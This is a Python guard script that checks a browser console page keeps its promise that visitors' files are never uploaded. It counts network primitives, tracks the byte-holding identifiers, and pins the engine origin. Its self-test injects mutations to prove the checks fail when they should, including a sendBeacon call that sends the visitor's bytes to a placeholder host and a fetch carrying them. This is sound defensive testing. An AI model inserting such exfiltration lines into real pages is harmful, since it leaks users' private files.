#!/usr/bin/env python3
"""The console says the visitor's file never leaves the browser. This holds that sentence.

The page tells a visitor "Nothing is uploaded: the page is read in the browser and never
leaves it", and its meta description says the file never leaves the browser. Both were true
of the code as written and nothing checked them, so they would have stopped being true the
first time someone added a fetch that carried the bytes.

Five rules, each proved able to fail by --self-test:

  1. Every network reach in the page is enumerated with a count. A second fetch is a change
     to what the page contacts, and has to be added here deliberately.
  2. The visitor's bytes reach nothing but the in-tab filesystem: the identifiers that hold
     them never appear in the arguments of a network call.
  3. The claim is still on the page, in the prose and in the meta description, so the guard
     cannot pass by the sentence being deleted.
  4. ?engine= is pinned to this page's own origin. The analyser is what reads the file, so a
     link that points it at another host defeats rules 1 and 2 without touching either.
  5. No other page publishes the same promise without being enumerated here. The claim is on
     two pages today, the console and the front page; a third page can repeat it, and this is
     where that would be noticed rather than assumed.

    python3 scripts/check_console_local.py
    python3 scripts/check_console_local.py --self-test
"""

from __future__ import annotations

import argparse
import os
import re
import sys

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
CONSOLE = os.path.join(ROOT, "docs", "console.html")

# Every way this page can reach the network, and how many times each is allowed. The reason
# is printed when the count changes, because the count changing is the thing being reviewed.
NETWORK = {
    "fetch(": (1, "the engine and sample files, from this page's own ./engine/ directory"),
    "loadScript(": (2, "one definition and one call: the Pyodide loader tag"),
    "tag.src =": (1, "the script tag loadScript appends, pointing at the pinned CDN source"),
    "sendBeacon": (0, "a beacon is an upload by definition"),
    "XMLHttpRequest": (0, "a request by hand is not needed and would carry anything"),
    "WebSocket": (0, "a socket is an upload channel"),
    "EventSource": (0, "a stream is not needed and is a network reach"),
    "importScripts": (0, "a worker is a second execution path; add it here deliberately"),
    "new Worker": (0, "a worker is a second execution path; add it here deliberately"),
}

# What holds the visitor's bytes: the FileReader's result, the paste box's text, and the
# `bytes` identifier ownBytes hands on. None of these may appear in a network call.
TAINT = [r"reader\.result", r"ownPaste\.value", r"\bbytes\b"]

# Each family of wording that publishes the promise, and the pages allowed to publish it. Both
# directions are checked per family: a page that starts publishing a family must be added here,
# and an entry that stops publishing it must be removed, so neither list can go stale.
# The rule when adding one: a promise is held by the wording that publishes it, not by the
# wording you wish it used. A family is enumerated per phrasing, so each fails on its own.
FAMILIES = {
    "never-leaves": (
        re.compile(r"\b(file|page|kit|source)\b[^.]{0,120}?\bnever leaves\b", re.I | re.S),
        {"console.html", "index.html"},
    ),
    "not-sent": (
        re.compile(r"\bnothing you (paste|open)\b[^.]{0,160}?\bis sent\b", re.I | re.S),
        {"privacy.html"},
    ),
}
# The privacy page's exact wording, pinned, because a pattern alone would let the sentence be
# reworded into something weaker that still matched. It is the page a visitor is sent to when
# they ask what happens to their file.
PRIVACY_PAGE = "privacy.html"
PRIVACY_WORDING = "Nothing you paste or open in the console is sent to it"

ORIGIN_PIN = [
    'URLSearchParams(location.search).get("engine")',
    "new URL(asked, location.href)",
    "resolved.origin !== location.origin",
    "var base = engineBase();",
]


def problems(page: str, docs: dict = None) -> list:
    out = []
    flat = re.sub(r"\s+", " ", page)

    for primitive, (allowed, why) in NETWORK.items():
        found = page.count(primitive)
        if found != allowed:
            out.append("network: %r appears %d time(s), enumerated as %d (%s)"
                       % (primitive, found, allowed, why))

    calls = re.findall(r"fetch\(([^;]*?)\)", page) + re.findall(r"loadScript\(([^)]*)\)", page)
    for call in calls:
        for taint in TAINT:
            if re.search(taint, call):
                out.append("bytes: %s appears in the argument of a network call: %r"
                           % (taint, call.strip()[:90]))

    if "Nothing is uploaded" not in flat or "never leaves it" not in flat:
        out.append("claim: the console no longer says the page is read in the browser and never leaves it")
    if "the file never leaves the browser" not in flat:
        out.append("claim: the meta description no longer says the file never leaves the browser")

    if "pyodide.FS.writeFile(ownPath, bytes)" not in page:
        out.append("bytes: the visitor's bytes are no longer written to the in-tab filesystem, "
                   "so the rule above would pass with nothing analysed")

    if docs is not None:
        for family, (pattern, pages) in sorted(FAMILIES.items()):
            claiming = {name for name, text in docs.items() if pattern.search(text)}
            for name in sorted(claiming - pages):
                out.append("claim-page: docs/%s publishes the %s promise and is not enumerated "
                           "for that family; add it there and say what holds it" % (name, family))
            for name in sorted(pages - claiming):
                out.append("claim-page: the %s family lists docs/%s, which no longer publishes "
                           "that wording; remove the entry rather than leaving it stale"
                           % (family, name))
        if PRIVACY_WORDING not in docs.get(PRIVACY_PAGE, ""):
            out.append("claim-page: docs/%s no longer says %r, the promise in its own words"
                       % (PRIVACY_PAGE, PRIVACY_WORDING))

    reads = page.count('URLSearchParams(location.search).get("engine")')
    if reads != 1:
        out.append("origin: the engine parameter is read %d times; it must be read in one place" % reads)
    for needle in ORIGIN_PIN[1:]:
        if needle not in page:
            out.append("origin: %r is gone, so ?engine= can point the analyser at another host" % needle)
    return out


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--self-test", action="store_true")
    args = ap.parse_args()
    page = open(CONSOLE, encoding="utf-8").read()
    docs = {}
    for name in sorted(os.listdir(os.path.dirname(CONSOLE))):
        if name.endswith(".html"):
            docs[name] = open(os.path.join(os.path.dirname(CONSOLE), name), encoding="utf-8").read()

    if args.self_test:
        found = problems(page, docs)
        if found:
            print("self-test: the committed console does not pass: %s" % "; ".join(found))
            return 1
        mutations = {
            "a fetch that carries the bytes": (
                page.replace("fetch(base + path, { cache: \"no-cache\" })",
                             "fetch(base + path, { cache: \"no-cache\", body: bytes })"), {"bytes"}),
            "a beacon added": (
                page + "\nnavigator.sendBeacon('https://example/', bytes);\n", {"network"}),
            "the prose claim deleted": (
                page.replace("Nothing is uploaded", "Nothing is kept"), {"claim"}),
            "the origin comparison removed": (
                page.replace("resolved.origin !== location.origin", "false"), {"origin"}),
            "the guarded base bypassed": (
                page.replace("var base = engineBase();", "var base = ENGINE_BASE;"), {"origin"}),
            "the bytes never reaching the analyser": (
                page.replace("pyodide.FS.writeFile(ownPath, bytes)",
                             "pyodide.FS.writeFile(ownPath, new Uint8Array())"), {"bytes"}),
        }
        docs_with_new = dict(docs, newpage="<p>your file never leaves the browser</p>")
        mutations["a third page publishing the promise"] = (
            (page, docs_with_new), {"claim-page"})
        docs_without = dict(docs, **{"index.html": docs["index.html"].replace("never leaves", "stays")})
        mutations["an enumerated page dropping the promise"] = (
            (page, docs_without), {"claim-page"})
        docs_with_new_sent = dict(docs, otherpage="<p>Nothing you paste into it is sent anywhere.</p>")
        mutations["a third page publishing the not-sent wording"] = (
            (page, docs_with_new_sent), {"claim-page"})
        docs_without_privacy = dict(docs, **{PRIVACY_PAGE: docs[PRIVACY_PAGE].replace(
            PRIVACY_WORDING, "Nothing you paste is kept")})
        mutations["the privacy page dropping the promise"] = (
            (page, docs_without_privacy), {"claim-page"})
        for name, (mutated, expected) in mutations.items():
            tags = {p.split(":")[0] for p in problems(mutated[0] if isinstance(mutated, tuple) else mutated,
                                                       mutated[1] if isinstance(mutated, tuple) else docs)}
            if not expected <= tags:
                print("self-test: %s was accepted; expected %s, got %s"
                      % (name, sorted(expected), sorted(tags) or "no problem"))
                return 1
        print("self-test: the console passes, and each of %d breakages is caught" % len(mutations))
        return 0

    found = problems(page, docs)
    if found:
        print("\n".join(found))
        return 1
    quiet = sum(page.count(k) for k in ("sendBeacon", "XMLHttpRequest", "WebSocket",
                                        "EventSource", "importScripts", "new Worker"))
    print("console-local: 5 rules; %d page(s) publish the never-leaves wording and %s the "
          "not-sent wording, all enumerated; "
          "network reaches fetch %d, loadScript %d (one of them the "
          "definition), script tag %d, other primitives %d; 1 origin pin; the visitor's bytes "
          "reach the in-tab filesystem and nothing else"
          % (len(FAMILIES["never-leaves"][1]), PRIVACY_PAGE, page.count("fetch("), page.count("loadScript("), page.count("tag.src ="), quiet))
    return 0


if __name__ == "__main__":
    sys.exit(main())
